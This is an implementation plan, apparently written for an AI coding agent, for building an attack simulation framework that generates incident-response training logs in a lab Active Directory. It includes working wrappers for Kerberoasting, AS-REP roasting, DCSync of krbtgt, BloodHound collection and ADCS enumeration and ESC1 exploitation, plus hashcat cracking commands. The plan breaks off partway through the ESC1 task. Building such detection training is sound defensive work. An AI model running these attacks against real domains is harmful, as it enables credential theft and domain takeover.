# Attack Simulation Framework Implementation Plan

> **For Claude:** REQUIRED SUB-SKILL: Use superpowers:executing-plans to implement this plan task-by-task.

**Goal:** Build a self-contained attack simulation framework on Kali VM that generates realistic IR training logs via an interactive TUI menu.

**Architecture:** Python framework at `/opt/attack-sim/` with Textual TUI menu, library modules for difficulty/timing/logging, wrapper scripts for impacket/certipy/bloodhound tools, and three kill-chain scenarios. Deployed via Ansible role.

**Tech Stack:** Python 3.11+, Textual (TUI), impacket, certipy-ad, bloodhound-python, pypykatz, Ansible

---

## Task 1: Create Framework Directory Structure

**Files:**
- Create: `attack-sim/` (framework root)
- Create: `attack-sim/__init__.py`
- Create: `attack-sim/lib/__init__.py`

**Step 1: Create directory structure**

```bash
cd /root/SCRAM/.worktrees/attack-sim
mkdir -p attack-sim/{lib,atomic-attacks,killchains,logs}
touch attack-sim/__init__.py attack-sim/lib/__init__.py
```

**Step 2: Verify structure**

```bash
tree attack-sim/
```

Expected:
```
attack-sim/
├── __init__.py
├── atomic-attacks/
├── killchains/
├── lib/
│   └── __init__.py
└── logs/
```

**Step 3: Commit**

```bash
git add attack-sim/
git commit -m "feat(attack-sim): create framework directory structure"
```

---

## Task 2: Implement Difficulty Module

**Files:**
- Create: `attack-sim/lib/difficulty.py`
- Create: `attack-sim/lib/test_difficulty.py`

**Step 1: Write the difficulty module**

```python
# attack-sim/lib/difficulty.py
"""Difficulty profiles that adjust attack timing, verbosity, and cleanup behavior."""

import random
import time
from dataclasses import dataclass
from enum import Enum
from typing import Dict, List, Optional


class DifficultyLevel(Enum):
    EASY = "easy"
    MEDIUM = "medium"
    HARD = "hard"


@dataclass
class DifficultyConfig:
    """Configuration for a difficulty level."""
    min_delay: float  # seconds
    max_delay: float  # seconds
    verbose: bool
    cleanup: bool
    tool_flags: Dict[str, List[str]]  # tool_name -> extra flags


DIFFICULTY_CONFIGS: Dict[DifficultyLevel, DifficultyConfig] = {
    DifficultyLevel.EASY: DifficultyConfig(
        min_delay=1.0,
        max_delay=5.0,
        verbose=True,
        cleanup=False,
        tool_flags={
            "impacket": ["-debug"],
            "certipy": ["-debug"],
            "bloodhound": ["-v"],
        }
    ),
    DifficultyLevel.MEDIUM: DifficultyConfig(
        min_delay=5.0,
        max_delay=30.0,
        verbose=False,
        cleanup=False,
        tool_flags={
            "impacket": [],
            "certipy": [],
            "bloodhound": [],
        }
    ),
    DifficultyLevel.HARD: DifficultyConfig(
        min_delay=30.0,
        max_delay=120.0,
        verbose=False,
        cleanup=True,
        tool_flags={
            "impacket": [],
            "certipy": [],
            "bloodhound": [],
        }
    ),
}


class DifficultyProfile:
    """Manages difficulty-based behavior for attacks."""

    def __init__(self, level: str | DifficultyLevel):
        if isinstance(level, str):
            level = DifficultyLevel(level.lower())
        self.level = level
        self.config = DIFFICULTY_CONFIGS[level]

    def delay(self, multiplier: float = 1.0) -> float:
        """Sleep for a random duration based on difficulty. Returns actual sleep time."""
        sleep_time = random.uniform(
            self.config.min_delay * multiplier,
            self.config.max_delay * multiplier
        )
        time.sleep(sleep_time)
        return sleep_time

    def get_tool_flags(self, tool: str) -> List[str]:
        """Get extra CLI flags for a tool based on difficulty."""
        return self.config.tool_flags.get(tool, [])

    def should_cleanup(self) -> bool:
        """Whether to clean up artifacts after attack."""
        return self.config.cleanup

    def is_verbose(self) -> bool:
        """Whether to run tools in verbose mode."""
        return self.config.verbose

    def get_delay_range(self) -> tuple[float, float]:
        """Get the min/max delay range for display purposes."""
        return (self.config.min_delay, self.config.max_delay)
```

**Step 2: Write tests**

```python
# attack-sim/lib/test_difficulty.py
"""Tests for difficulty module."""

import time
from difficulty import DifficultyProfile, DifficultyLevel


def test_easy_profile_short_delays():
    profile = DifficultyProfile("easy")
    min_d, max_d = profile.get_delay_range()
    assert min_d == 1.0
    assert max_d == 5.0


def test_hard_profile_long_delays():
    profile = DifficultyProfile("hard")
    min_d, max_d = profile.get_delay_range()
    assert min_d == 30.0
    assert max_d == 120.0


def test_easy_is_verbose():
    profile = DifficultyProfile(DifficultyLevel.EASY)
    assert profile.is_verbose() is True


def test_hard_should_cleanup():
    profile = DifficultyProfile("hard")
    assert profile.should_cleanup() is True


def test_medium_no_cleanup():
    profile = DifficultyProfile("medium")
    assert profile.should_cleanup() is False


def test_tool_flags_easy():
    profile = DifficultyProfile("easy")
    flags = profile.get_tool_flags("impacket")
    assert "-debug" in flags


def test_tool_flags_medium():
    profile = DifficultyProfile("medium")
    flags = profile.get_tool_flags("impacket")
    assert flags == []


def test_delay_within_range():
    profile = DifficultyProfile("easy")
    start = time.time()
    actual = profile.delay()
    elapsed = time.time() - start
    assert 1.0 <= actual <= 5.0
    assert 1.0 <= elapsed <= 6.0  # Allow some tolerance


if __name__ == "__main__":
    test_easy_profile_short_delays()
    test_hard_profile_long_delays()
    test_easy_is_verbose()
    test_hard_should_cleanup()
    test_medium_no_cleanup()
    test_tool_flags_easy()
    test_tool_flags_medium()
    print("All tests passed!")
```

**Step 3: Run tests**

```bash
cd attack-sim/lib && python3 test_difficulty.py
```

Expected: `All tests passed!`

**Step 4: Commit**

```bash
git add attack-sim/lib/difficulty.py attack-sim/lib/test_difficulty.py
git commit -m "feat(attack-sim): add difficulty profile module with tests"
```

---

## Task 3: Implement Logging Module

**Files:**
- Create: `attack-sim/lib/logging.py`

**Step 1: Write the logging module**

```python
# attack-sim/lib/logging.py
"""Attack logging for operator review and answer key generation."""

import json
import os
from dataclasses import dataclass, field, asdict
from datetime import datetime
from pathlib import Path
from typing import Any, Dict, List, Optional


@dataclass
class AttackStep:
    """Record of a single attack step."""
    timestamp: str
    technique_id: str
    technique_name: str
    tool: str
    command: str
    success: bool
    output: str = ""
    artifacts: List[str] = field(default_factory=list)
    credentials: Dict[str, str] = field(default_factory=dict)


@dataclass
class AttackLog:
    """Full log of an attack scenario or atomic test."""
    scenario_name: str
    start_time: str
    difficulty: str
    target_domain: str
    dry_run: bool = False
    steps: List[AttackStep] = field(default_factory=list)
    end_time: Optional[str] = None

    def add_step(self, step: AttackStep) -> None:
        self.steps.append(step)

    def finish(self) -> None:
        self.end_time = datetime.now().isoformat()


class AttackLogger:
    """Manages attack logging and answer key generation."""

    def __init__(self, logs_dir: str = "/opt/attack-sim/logs"):
        self.logs_dir = Path(logs_dir)
        self.logs_dir.mkdir(parents=True, exist_ok=True)
        self.current_log: Optional[AttackLog] = None

    def start_scenario(
        self,
        scenario_name: str,
        difficulty: str,
        target_domain: str,
        dry_run: bool = False
    ) -> AttackLog:
        """Start logging a new scenario."""
        self.current_log = AttackLog(
            scenario_name=scenario_name,
            start_time=datetime.now().isoformat(),
            difficulty=difficulty,
            target_domain=target_domain,
            dry_run=dry_run,
        )
        return self.current_log

    def log_step(
        self,
        technique_id: str,
        technique_name: str,
        tool: str,
        command: str,
        success: bool,
        output: str = "",
        artifacts: Optional[List[str]] = None,
        credentials: Optional[Dict[str, str]] = None,
    ) -> AttackStep:
        """Log an attack step."""
        step = AttackStep(
            timestamp=datetime.now().isoformat(),
            technique_id=technique_id,
            technique_name=technique_name,
            tool=tool,
            command=command,
            success=success,
            output=output,
            artifacts=artifacts or [],
            credentials=credentials or {},
        )
        if self.current_log:
            self.current_log.add_step(step)
        return step

    def finish_scenario(self) -> tuple[Path, Path]:
        """Finish logging and write output files. Returns (log_path, answer_key_path)."""
        if not self.current_log:
            raise RuntimeError("No active scenario to finish")

        self.current_log.finish()
        timestamp = datetime.now().strftime("%Y-%m-%d_%H-%M-%S")
        safe_name = self.current_log.scenario_name.replace(" ", "_").lower()

        # Write JSON log
        log_path = self.logs_dir / f"{timestamp}_{safe_name}.json"
        with open(log_path, "w") as f:
            json.dump(asdict(self.current_log), f, indent=2)

        # Write answer key
        answer_path = self.logs_dir / f"{timestamp}_{safe_name}_answers.md"
        self._write_answer_key(answer_path)

        self.current_log = None
        return log_path, answer_path

    def _write_answer_key(self, path: Path) -> None:
        """Generate answer key markdown file."""
        log = self.current_log
        if not log:
            return

        lines = [
            f"# Answer Key: {log.scenario_name}",
            "",
            f"**Difficulty:** {log.difficulty}",
            f"**Target Domain:** {log.target_domain}",
            f"**Start Time:** {log.start_time}",
            f"**End Time:** {log.end_time}",
            "",
            "## Attack Timeline",
            "",
            "| Time | Technique | Tool | Success |",
            "|------|-----------|------|---------|",
        ]

        for step in log.steps:
            time_short = step.timestamp.split("T")[1].split(".")[0]
            lines.append(
                f"| {time_short} | {step.technique_id}: {step.technique_name} | {step.tool} | {'✓' if step.success else '✗'} |"
            )

        lines.extend([
            "",
            "## Expected Log Sources",
            "",
            "| Technique | Windows Security | Sysmon |",
            "|-----------|-----------------|--------|",
        ])

        # Map techniques to expected events
        event_map = {
            "T1558.003": ("4769 (TGS request, RC4)", ""),
            "T1558.004": ("4768 (AS-REQ, no preauth)", ""),
            "T1003.006": ("4662 (DS-Replication)", ""),
            "T1087.002": ("4662 (LDAP queries)", "3 (Network)"),
            "T1550.002": ("4624 (Type 9 logon)", "1 (Process)"),
            "T1649": ("4886, 4887 (cert request)", ""),
        }

        seen_techniques = set()
        for step in log.steps:
            if step.technique_id in seen_techniques:
                continue
            seen_techniques.add(step.technique_id)
            sec, sysmon = event_map.get(step.technique_id, ("", ""))
            lines.append(f"| {step.technique_id} | {sec} | {sysmon} |")

        lines.extend([
            "",
            "## IOCs to Find",
            "",
        ])

        # Extract IOCs from steps
        for step in log.steps:
            if step.credentials:
                lines.append(f"- **Credentials obtained:** {list(step.credentials.keys())}")
            if step.artifacts:
                lines.append(f"- **Artifacts:** {', '.join(step.artifacts)}")

        lines.extend([
            "",
            "## Sample Queries",
            "",
            "### Wazuh",
            "```",
            f'rule.mitre.id:"{log.steps[0].technique_id if log.steps else "T1558"}"',
            "```",
            "",
            "### Velociraptor",
            "```sql",
            "SELECT * FROM source(artifact='Windows.EventLogs.EvtxHunter')",
            f"WHERE EventID IN (4769, 4768, 4662, 4624)",
            "```",
        ])

        with open(path, "w") as f:
            f.write("\n".join(lines))
```

**Step 2: Commit**

```bash
git add attack-sim/lib/logging.py
git commit -m "feat(attack-sim): add attack logging and answer key generation"
```

---

## Task 4: Implement Executor Module

**Files:**
- Create: `attack-sim/lib/executor.py`

**Step 1: Write the executor module**

```python
# attack-sim/lib/executor.py
"""Attack executor that runs tools with difficulty-based timing and logging."""

import subprocess
import shlex
from dataclasses import dataclass
from pathlib import Path
from typing import Callable, List, Optional

from .difficulty import DifficultyProfile
from .logging import AttackLogger, AttackStep


@dataclass
class AttackResult:
    """Result of executing an attack."""
    success: bool
    output: str
    return_code: int
    command: str


class AttackExecutor:
    """Executes attacks with proper timing, logging, and difficulty adjustments."""

    VENV_PATH = "/opt/attack-sim/venv/bin"

    def __init__(
        self,
        difficulty: DifficultyProfile,
        logger: AttackLogger,
        dry_run: bool = False,
        output_callback: Optional[Callable[[str], None]] = None,
    ):
        self.difficulty = difficulty
        self.logger = logger
        self.dry_run = dry_run
        self.output_callback = output_callback or print

    def _get_tool_path(self, tool: str) -> str:
        """Get full path to tool in venv."""
        # Map common tool names to their script names
        tool_map = {
            "GetUserSPNs": "GetUserSPNs.py",
            "GetNPUsers": "GetNPUsers.py",
            "secretsdump": "secretsdump.py",
            "getTGT": "getTGT.py",
            "getST": "getST.py",
            "psexec": "psexec.py",
            "wmiexec": "wmiexec.py",
            "certipy": "certipy",
            "bloodhound-python": "bloodhound-python",
        }
        script = tool_map.get(tool, tool)
        return f"{self.VENV_PATH}/{script}"

    def run(
        self,
        technique_id: str,
        technique_name: str,
        tool: str,
        args: List[str],
        delay_before: bool = True,
        delay_after: bool = True,
        delay_multiplier: float = 1.0,
    ) -> AttackResult:
        """
        Execute an attack tool.

        Args:
            technique_id: MITRE ATT&CK technique ID (e.g., T1558.003)
            technique_name: Human-readable technique name
            tool: Tool name (e.g., GetUserSPNs)
            args: Command-line arguments
            delay_before: Whether to delay before execution
            delay_after: Whether to delay after execution
            delay_multiplier: Multiply delays by this factor
        """
        # Add difficulty-based flags
        tool_category = "impacket" if tool in ["GetUserSPNs", "GetNPUsers", "secretsdump", "psexec"] else tool
        extra_flags = self.difficulty.get_tool_flags(tool_category)

        # Build command
        tool_path = self._get_tool_path(tool)
        full_args = extra_flags + args
        command = f"{tool_path} {' '.join(shlex.quote(a) for a in full_args)}"

        self.output_callback(f"[*] {technique_id}: {technique_name}")
        self.output_callback(f"    Tool: {tool}")

        # Pre-execution delay
        if delay_before:
            delay = self.difficulty.delay(delay_multiplier)
            self.output_callback(f"    Waiting {delay:.1f}s...")

        # Execute or simulate
        if self.dry_run:
            self.output_callback(f"    [DRY RUN] Would execute: {command}")
            result = AttackResult(
                success=True,
                output="[DRY RUN]",
                return_code=0,
                command=command,
            )
        else:
            self.output_callback(f"    Executing: {tool} ...")
            try:
                proc = subprocess.run(
                    command,
                    shell=True,
                    capture_output=True,
                    text=True,
                    timeout=300,
                )
                result = AttackResult(
                    success=proc.returncode == 0,
                    output=proc.stdout + proc.stderr,
                    return_code=proc.returncode,
                    command=command,
                )
            except subprocess.TimeoutExpired:
                result = AttackResult(
                    success=False,
                    output="Command timed out after 300s",
                    return_code=-1,
                    command=command,
                )
            except Exception as e:
                result = AttackResult(
                    success=False,
                    output=str(e),
                    return_code=-1,
                    command=command,
                )

        # Log the step
        self.logger.log_step(
            technique_id=technique_id,
            technique_name=technique_name,
            tool=tool,
            command=command,
            success=result.success,
            output=result.output[:1000],  # Truncate long output
        )

        status = "✓" if result.success else "✗"
        self.output_callback(f"    Result: {status}")

        # Post-execution delay
        if delay_after:
            delay = self.difficulty.delay(delay_multiplier)
            self.output_callback(f"    Waiting {delay:.1f}s...")

        return result

    def run_raw(
        self,
        command: str,
        description: str,
        technique_id: str = "N/A",
    ) -> AttackResult:
        """Run a raw shell command (for non-tool operations)."""
        self.output_callback(f"[*] {description}")

        if self.dry_run:
            self.output_callback(f"    [DRY RUN] Would execute: {command}")
            return AttackResult(True, "[DRY RUN]", 0, command)

        try:
            proc = subprocess.run(
                command,
                shell=True,
                capture_output=True,
                text=True,
                timeout=60,
            )
            success = proc.returncode == 0
            self.output_callback(f"    Result: {'✓' if success else '✗'}")
            return AttackResult(success, proc.stdout + proc.stderr, proc.returncode, command)
        except Exception as e:
            self.output_callback(f"    Result: ✗ ({e})")
            return AttackResult(False, str(e), -1, command)
```

**Step 2: Commit**

```bash
git add attack-sim/lib/executor.py
git commit -m "feat(attack-sim): add attack executor with timing and logging"
```

---

## Task 5: Implement Configuration Module

**Files:**
- Create: `attack-sim/lib/config.py`
- Create: `attack-sim/config.example.yml`

**Step 1: Write the config module**

```python
# attack-sim/lib/config.py
"""Configuration loading for attack simulation framework."""

import yaml
from dataclasses import dataclass
from pathlib import Path
from typing import Dict, Optional


@dataclass
class DomainUser:
    username: str
    password: str


@dataclass
class DomainConfig:
    name: str
    dc_ip: str
    netbios: str
    users: Dict[str, DomainUser]


@dataclass
class Config:
    """Attack simulation configuration."""
    corporate_domain: DomainConfig
    ot_domain: DomainConfig
    targets: Dict[str, str]  # name -> IP

    @classmethod
    def load(cls, path: str = "/opt/attack-sim/config.yml") -> "Config":
        """Load configuration from YAML file."""
        with open(path) as f:
            data = yaml.safe_load(f)

        def parse_domain(d: dict) -> DomainConfig:
            users = {}
            for role, creds in d.get("users", {}).items():
                users[role] = DomainUser(
                    username=creds["user"],
                    password=creds["pass"],
                )
            return DomainConfig(
                name=d["name"],
                dc_ip=d["dc"],
                netbios=d.get("netbios", d["name"].split(".")[0].upper()),
                users=users,
            )

        return cls(
            corporate_domain=parse_domain(data["domains"]["corporate"]),
            ot_domain=parse_domain(data["domains"]["ot"]),
            targets=data.get("targets", {}),
        )

    def get_user_creds(self, domain: str, role: str) -> tuple[str, str, str]:
        """Get (domain, username, password) for a user role."""
        dom = self.corporate_domain if "esn.local" in domain.lower() else self.ot_domain
        user = dom.users.get(role)
        if not user:
            raise ValueError(f"Unknown user role: {role}")
        return (dom.name, user.username, user.password)
```

**Step 2: Write example config**

```yaml
# attack-sim/config.example.yml
# This file is templated by Ansible with actual values from inventory

domains:
  corporate:
    name: esn.local
    netbios: ESN
    dc: 10.10.10.10
    users:
      low_priv:
        user: jsmith
        pass: Summer2024!
      service:
        user: svc_backup
        pass: BackupPass123!
  ot:
    name: esn-ot.local
    netbios: ESN-OT
    dc: 10.10.20.10
    users:
      low_priv:
        user: osmith
        pass: OTPass2024!

targets:
  historian: 10.10.20.20
  hmi: 10.10.30.30
  ca: 10.10.10.11
```

**Step 3: Commit**

```bash
git add attack-sim/lib/config.py attack-sim/config.example.yml
git commit -m "feat(attack-sim): add configuration loading module"
```

---

## Task 6: Implement Kerberoasting Atomic Attack

**Files:**
- Create: `attack-sim/atomic-attacks/kerberoast.py`

**Step 1: Write the kerberoast attack**

```python
#!/usr/bin/env python3
# attack-sim/atomic-attacks/kerberoast.py
"""
Kerberoasting attack - T1558.003

Queries domain for SPNs running under user accounts and requests TGS tickets
for offline cracking.
"""

import sys
from pathlib import Path

# Add parent to path for imports
sys.path.insert(0, str(Path(__file__).parent.parent))

from lib.config import Config
from lib.difficulty import DifficultyProfile
from lib.logging import AttackLogger
from lib.executor import AttackExecutor


TECHNIQUE_ID = "T1558.003"
TECHNIQUE_NAME = "Kerberoasting"


def run(
    config: Config,
    difficulty: DifficultyProfile,
    logger: AttackLogger,
    dry_run: bool = False,
    output_callback=print,
) -> bool:
    """
    Execute Kerberoasting attack.

    Returns True if successful.
    """
    executor = AttackExecutor(difficulty, logger, dry_run, output_callback)
    domain = config.corporate_domain

    # Get credentials
    _, username, password = config.get_user_creds("esn.local", "low_priv")

    # Build impacket command
    target = f"{domain.name}/{username}:{password}"
    args = [
        target,
        "-dc-ip", domain.dc_ip,
        "-request",
        "-outputfile", "/tmp/kerberoast_hashes.txt",
    ]

    result = executor.run(
        technique_id=TECHNIQUE_ID,
        technique_name=TECHNIQUE_NAME,
        tool="GetUserSPNs",
        args=args,
    )

    if result.success:
        output_callback("\n[+] Kerberoasting complete!")
        output_callback("    Hashes saved to: /tmp/kerberoast_hashes.txt")
        output_callback("    Crack with: hashcat -m 13100 kerberoast_hashes.txt wordlist.txt")

    return result.success


def main():
    """CLI entry point."""
    import argparse
    parser = argparse.ArgumentParser(description=f"{TECHNIQUE_ID}: {TECHNIQUE_NAME}")
    parser.add_argument("--difficulty", "-d", choices=["easy", "medium", "hard"], default="medium")
    parser.add_argument("--dry-run", action="store_true", help="Don't execute, just show commands")
    parser.add_argument("--config", "-c", default="/opt/attack-sim/config.yml")
    args = parser.parse_args()

    config = Config.load(args.config)
    difficulty = DifficultyProfile(args.difficulty)
    logger = AttackLogger()

    logger.start_scenario(TECHNIQUE_NAME, args.difficulty, config.corporate_domain.name, args.dry_run)

    success = run(config, difficulty, logger, args.dry_run)

    log_path, answer_path = logger.finish_scenario()
    print(f"\n[*] Log saved to: {log_path}")
    print(f"[*] Answer key: {answer_path}")

    return 0 if success else 1


if __name__ == "__main__":
    sys.exit(main())
```

**Step 2: Commit**

```bash
chmod +x attack-sim/atomic-attacks/kerberoast.py
git add attack-sim/atomic-attacks/kerberoast.py
git commit -m "feat(attack-sim): add kerberoasting atomic attack"
```

---

## Task 7: Implement AS-REP Roasting Atomic Attack

**Files:**
- Create: `attack-sim/atomic-attacks/asreproast.py`

**Step 1: Write the AS-REP roast attack**

```python
#!/usr/bin/env python3
# attack-sim/atomic-attacks/asreproast.py
"""
AS-REP Roasting attack - T1558.004

Queries domain for users without Kerberos pre-authentication and extracts
their TGT for offline cracking.
"""

import sys
from pathlib import Path

sys.path.insert(0, str(Path(__file__).parent.parent))

from lib.config import Config
from lib.difficulty import DifficultyProfile
from lib.logging import AttackLogger
from lib.executor import AttackExecutor


TECHNIQUE_ID = "T1558.004"
TECHNIQUE_NAME = "AS-REP Roasting"


def run(
    config: Config,
    difficulty: DifficultyProfile,
    logger: AttackLogger,
    dry_run: bool = False,
    output_callback=print,
) -> bool:
    """Execute AS-REP Roasting attack."""
    executor = AttackExecutor(difficulty, logger, dry_run, output_callback)
    domain = config.corporate_domain

    _, username, password = config.get_user_creds("esn.local", "low_priv")

    target = f"{domain.name}/{username}:{password}"
    args = [
        target,
        "-dc-ip", domain.dc_ip,
        "-request",
        "-format", "hashcat",
        "-outputfile", "/tmp/asrep_hashes.txt",
    ]

    result = executor.run(
        technique_id=TECHNIQUE_ID,
        technique_name=TECHNIQUE_NAME,
        tool="GetNPUsers",
        args=args,
    )

    if result.success:
        output_callback("\n[+] AS-REP Roasting complete!")
        output_callback("    Hashes saved to: /tmp/asrep_hashes.txt")
        output_callback("    Crack with: hashcat -m 18200 asrep_hashes.txt wordlist.txt")

    return result.success


def main():
    import argparse
    parser = argparse.ArgumentParser(description=f"{TECHNIQUE_ID}: {TECHNIQUE_NAME}")
    parser.add_argument("--difficulty", "-d", choices=["easy", "medium", "hard"], default="medium")
    parser.add_argument("--dry-run", action="store_true")
    parser.add_argument("--config", "-c", default="/opt/attack-sim/config.yml")
    args = parser.parse_args()

    config = Config.load(args.config)
    difficulty = DifficultyProfile(args.difficulty)
    logger = AttackLogger()

    logger.start_scenario(TECHNIQUE_NAME, args.difficulty, config.corporate_domain.name, args.dry_run)
    success = run(config, difficulty, logger, args.dry_run)
    log_path, answer_path = logger.finish_scenario()

    print(f"\n[*] Log saved to: {log_path}")
    print(f"[*] Answer key: {answer_path}")
    return 0 if success else 1


if __name__ == "__main__":
    sys.exit(main())
```

**Step 2: Commit**

```bash
chmod +x attack-sim/atomic-attacks/asreproast.py
git add attack-sim/atomic-attacks/asreproast.py
git commit -m "feat(attack-sim): add AS-REP roasting atomic attack"
```

---

## Task 8: Implement DCSync Atomic Attack

**Files:**
- Create: `attack-sim/atomic-attacks/dcsync.py`

**Step 1: Write the DCSync attack**

```python
#!/usr/bin/env python3
# attack-sim/atomic-attacks/dcsync.py
"""
DCSync attack - T1003.006

Uses directory replication to extract password hashes from domain controller.
Requires DCSync rights (Replicating Directory Changes).
"""

import sys
from pathlib import Path

sys.path.insert(0, str(Path(__file__).parent.parent))

from lib.config import Config
from lib.difficulty import DifficultyProfile
from lib.logging import AttackLogger
from lib.executor import AttackExecutor


TECHNIQUE_ID = "T1003.006"
TECHNIQUE_NAME = "DCSync"


def run(
    config: Config,
    difficulty: DifficultyProfile,
    logger: AttackLogger,
    target_user: str = "krbtgt",
    domain_admin_user: str = None,
    domain_admin_pass: str = None,
    dry_run: bool = False,
    output_callback=print,
) -> bool:
    """
    Execute DCSync attack.

    Args:
        target_user: User to extract (default: krbtgt for golden ticket)
        domain_admin_user: DA username (if None, uses config)
        domain_admin_pass: DA password (if None, uses config)
    """
    executor = AttackExecutor(difficulty, logger, dry_run, output_callback)
    domain = config.corporate_domain

    # Use provided creds or fall back to config
    if domain_admin_user and domain_admin_pass:
        username, password = domain_admin_user, domain_admin_pass
    else:
        # This attack requires elevated privileges - using service account as placeholder
        _, username, password = config.get_user_creds("esn.local", "service")

    target = f"{domain.name}/{username}:{password}@{domain.dc_ip}"
    args = [
        target,
        "-just-dc-user", target_user,
        "-outputfile", f"/tmp/dcsync_{target_user}.txt",
    ]

    result = executor.run(
        technique_id=TECHNIQUE_ID,
        technique_name=TECHNIQUE_NAME,
        tool="secretsdump",
        args=args,
    )

    if result.success:
        output_callback(f"\n[+] DCSync complete for {target_user}!")
        output_callback(f"    Hashes saved to: /tmp/dcsync_{target_user}.txt")

    return result.success


def main():
    import argparse
    parser = argparse.ArgumentParser(description=f"{TECHNIQUE_ID}: {TECHNIQUE_NAME}")
    parser.add_argument("--difficulty", "-d", choices=["easy", "medium", "hard"], default="medium")
    parser.add_argument("--target-user", "-u", default="krbtgt", help="User to DCSync")
    parser.add_argument("--dry-run", action="store_true")
    parser.add_argument("--config", "-c", default="/opt/attack-sim/config.yml")
    args = parser.parse_args()

    config = Config.load(args.config)
    difficulty = DifficultyProfile(args.difficulty)
    logger = AttackLogger()

    logger.start_scenario(TECHNIQUE_NAME, args.difficulty, config.corporate_domain.name, args.dry_run)
    success = run(config, difficulty, logger, args.target_user, dry_run=args.dry_run)
    log_path, answer_path = logger.finish_scenario()

    print(f"\n[*] Log saved to: {log_path}")
    print(f"[*] Answer key: {answer_path}")
    return 0 if success else 1


if __name__ == "__main__":
    sys.exit(main())
```

**Step 2: Commit**

```bash
chmod +x attack-sim/atomic-attacks/dcsync.py
git add attack-sim/atomic-attacks/dcsync.py
git commit -m "feat(attack-sim): add DCSync atomic attack"
```

---

## Task 9: Implement BloodHound Collection Atomic Attack

**Files:**
- Create: `attack-sim/atomic-attacks/bloodhound_collect.py`

**Step 1: Write the BloodHound collection attack**

```python
#!/usr/bin/env python3
# attack-sim/atomic-attacks/bloodhound_collect.py
"""
BloodHound Collection - T1087.002

Collects Active Directory information for attack path analysis.
"""

import sys
from pathlib import Path

sys.path.insert(0, str(Path(__file__).parent.parent))

from lib.config import Config
from lib.difficulty import DifficultyProfile
from lib.logging import AttackLogger
from lib.executor import AttackExecutor


TECHNIQUE_ID = "T1087.002"
TECHNIQUE_NAME = "BloodHound Domain Collection"


def run(
    config: Config,
    difficulty: DifficultyProfile,
    logger: AttackLogger,
    collection_method: str = "Default",
    dry_run: bool = False,
    output_callback=print,
) -> bool:
    """Execute BloodHound collection."""
    executor = AttackExecutor(difficulty, logger, dry_run, output_callback)
    domain = config.corporate_domain

    _, username, password = config.get_user_creds("esn.local", "low_priv")

    args = [
        "-d", domain.name,
        "-u", username,
        "-p", password,
        "-dc", domain.dc_ip,
        "-c", collection_method,
        "--zip",
        "-op", "/tmp/bloodhound",
    ]

    result = executor.run(
        technique_id=TECHNIQUE_ID,
        technique_name=TECHNIQUE_NAME,
        tool="bloodhound-python",
        args=args,
    )

    if result.success:
        output_callback("\n[+] BloodHound collection complete!")
        output_callback("    Data saved to: /tmp/bloodhound_*.zip")

    return result.success


def main():
    import argparse
    parser = argparse.ArgumentParser(description=f"{TECHNIQUE_ID}: {TECHNIQUE_NAME}")
    parser.add_argument("--difficulty", "-d", choices=["easy", "medium", "hard"], default="medium")
    parser.add_argument("--collection", "-c", default="Default",
                        help="Collection method: Default, All, DCOnly, etc.")
    parser.add_argument("--dry-run", action="store_true")
    parser.add_argument("--config", default="/opt/attack-sim/config.yml")
    args = parser.parse_args()

    config = Config.load(args.config)
    difficulty = DifficultyProfile(args.difficulty)
    logger = AttackLogger()

    logger.start_scenario(TECHNIQUE_NAME, args.difficulty, config.corporate_domain.name, args.dry_run)
    success = run(config, difficulty, logger, args.collection, args.dry_run)
    log_path, answer_path = logger.finish_scenario()

    print(f"\n[*] Log saved to: {log_path}")
    print(f"[*] Answer key: {answer_path}")
    return 0 if success else 1


if __name__ == "__main__":
    sys.exit(main())
```

**Step 2: Commit**

```bash
chmod +x attack-sim/atomic-attacks/bloodhound_collect.py
git add attack-sim/atomic-attacks/bloodhound_collect.py
git commit -m "feat(attack-sim): add BloodHound collection atomic attack"
```

---

## Task 10: Implement ADCS Enumeration and ESC1 Atomic Attacks

**Files:**
- Create: `attack-sim/atomic-attacks/adcs_enum.py`
- Create: `attack-sim/atomic-attacks/adcs_esc1.py`

**Step 1: Write ADCS enumeration attack**

```python
#!/usr/bin/env python3
# attack-sim/atomic-attacks/adcs_enum.py
"""
ADCS Enumeration - T1649

Enumerate Active Directory Certificate Services for misconfigurations.
"""

import sys
from pathlib import Path

sys.path.insert(0, str(Path(__file__).parent.parent))

from lib.config import Config
from lib.difficulty import DifficultyProfile
from lib.logging import AttackLogger
from lib.executor import AttackExecutor


TECHNIQUE_ID = "T1649"
TECHNIQUE_NAME = "ADCS Enumeration"


def run(
    config: Config,
    difficulty: DifficultyProfile,
    logger: AttackLogger,
    dry_run: bool = False,
    output_callback=print,
) -> bool:
    """Execute ADCS enumeration."""
    executor = AttackExecutor(difficulty, logger, dry_run, output_callback)
    domain = config.corporate_domain

    _, username, password = config.get_user_creds("esn.local", "low_priv")

    args = [
        "find",
        "-u", f"{username}@{domain.name}",
        "-p", password,
        "-dc-ip", domain.dc_ip,
        "-vulnerable",
        "-stdout",
    ]

    result = executor.run(
        technique_id=TECHNIQUE_ID,
        technique_name=TECHNIQUE_NAME,
        tool="certipy",
        args=args,
    )

    if result.success:
        output_callback("\n[+] ADCS enumeration complete!")
        if "ESC1" in result.output:
            output_callback("    [!] ESC1 vulnerable template found!")

    return result.success


def main():
    import argparse
    parser = argparse.ArgumentParser(description=f"{TECHNIQUE_ID}: {TECHNIQUE_NAME}")
    parser.add_argument("--difficulty", "-d", choices=["easy", "medium", "hard"], default="medium")
    parser.add_argument("--dry-run", action="store_true")
    parser.add_argument("--config", "-c", default="/opt/attack-sim/config.yml")
    args = parser.parse_args()

    config = Config.load(args.config)
    difficulty = DifficultyProfile(args.difficulty)
    logger = AttackLogger()

    logger.start_scenario(TECHNIQUE_NAME, args.difficulty, config.corporate_domain.name, args.dry_run)
    success = run(config, difficulty, logger, args.dry_run)
    log_path, answer_path = logger.finish_scenario()

    print(f"\n[*] Log saved to: {log_path}")
    print(f"[*] Answer key: {answer_path}")
    return 0 if success else 1


if __name__ == "__main__":
    sys.exit(main())
```

**Step 2: Write ESC1 exploitation attack**

```python
#!/usr/bin/env python3
# attack-sim/atomic-attacks/adcs_esc1.py
"""
ADCS ESC1 Exploitation - T1649

Exploit misconfigured certificate template to obtain certificate as another user.
"""

import sys
from pathlib import Path

sys.path.insert(0, str(Path(__file__).parent.parent))

from lib.config import Config
from lib.difficulty import DifficultyProfile
from lib.logging import AttackLogger
from lib.executor import AttackExecutor


TECHNIQUE_ID = "T1649"
TECHNIQUE_NAME = "ADCS ESC1 Exploitation"


def run(
    config: Config,
    difficulty: DifficultyProfile,
    logger: AttackLogger,
    template_name: str = "VulnerableTemplate",
